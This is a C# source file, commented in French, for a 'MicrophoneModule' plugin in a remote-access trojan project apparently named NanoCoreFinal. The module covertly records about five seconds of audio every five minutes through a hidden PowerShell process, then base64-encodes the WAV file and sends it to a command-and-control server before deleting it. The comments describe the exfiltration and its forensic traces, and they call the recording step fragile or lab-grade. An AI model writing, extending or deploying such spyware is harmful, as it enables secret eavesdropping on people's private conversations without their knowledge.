// =============================================================================
// MicrophoneModule.cs — Capture audio périodique via PowerShell
// =============================================================================
// Rôle : si au moins un périphérique d'entrée audio est présent (waveIn), lancer
// une boucle qui tente d'enregistrer ~5 s de son, puis exfiltre le WAV en base64
// sous le préfixe C2 MICROPHONE:.
//
// Intégration :
//   • IPlugin, démarré depuis Program.Main() après WebcamModule.
//   • Intervalle entre tentatives : 300 000 ms (5 minutes).
//   • Fichiers temporaires : %TEMP%\mic_{Ticks}.wav (supprimés après envoi).
//
// Technique :
//   • waveInGetNumDevs (winmm.dll) — détection rapide « micro disponible ».
//   • Enregistrement délégué à powershell.exe -Command avec Add-Type / AxHost —
//     la chaîne embarquée est très fragile (CLSID, pas d'API Audio .NET standard) ;
//     en labo l'enregistrement peut échouer silencieusement (catch vide).
//
// Vie privée / forensics :
//   • Indicateur léger : processus PowerShell périodique sans fenêtre.
//   • Payload binaire entier dans l'URL /log (taille + bande passante).
// =============================================================================

using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Threading;

namespace NanoCoreFinal;

/// <summary>
/// Plugin : sonde micro (winmm) + enregistrement PowerShell + exfiltration WAV vers le C2.
/// </summary>
public class MicrophoneModule : IPlugin
{
	/// <inheritdoc />
	public string Name => "Microphone";

	/// <summary>
	/// Retourne le nombre de périphériques d'enregistrement waveIn installés.
	/// Si 0, le thread de capture ne fait rien (sortie immédiate du delegate).
	/// </summary>
	[DllImport("winmm.dll")]
	private static extern int waveInGetNumDevs();

	/// <summary>
	/// Démarre un thread d'arrière-plan ; ne bloque pas l'appelant.
	/// </summary>
	public void Start()
	{
		new Thread(() =>
		{
			if (waveInGetNumDevs() == 0)
			{
				return;
			}
			while (true)
			{
				bool flag = true;
				try
				{
					string text = Path.Combine(Path.GetTempPath(), "mic_" + DateTime.Now.Ticks + ".wav");
					Process process = new Process();
					process.StartInfo.FileName = "powershell.exe";
					// Tentative d'enregistrement 5 s puis Save vers text — implémentation douteuse / labo
					process.StartInfo.Arguments = "-Command \"Add-Type -AssemblyName System.Windows.Forms; $rec = New-Object System.Windows.Forms.AxHost('{0F5819E0-38AD-11D0-A404-00A0C9062809}'); $rec.Start(); Start-Sleep -Seconds 5; $rec.Stop(); $rec.Save('" + text + "')\"";
					process.StartInfo.UseShellExecute = false;
					process.StartInfo.CreateNoWindow = true;
					process.Start();
					process.WaitForExit(10000);
					if (File.Exists(text))
					{
						byte[] inArray = File.ReadAllBytes(text);
						Program.SendToC2("MICROPHONE:" + Convert.ToBase64String(inArray));
						File.Delete(text);
					}
				}
				catch
				{
				}
				Thread.Sleep(300000);
			}
		}).Start();
	}
}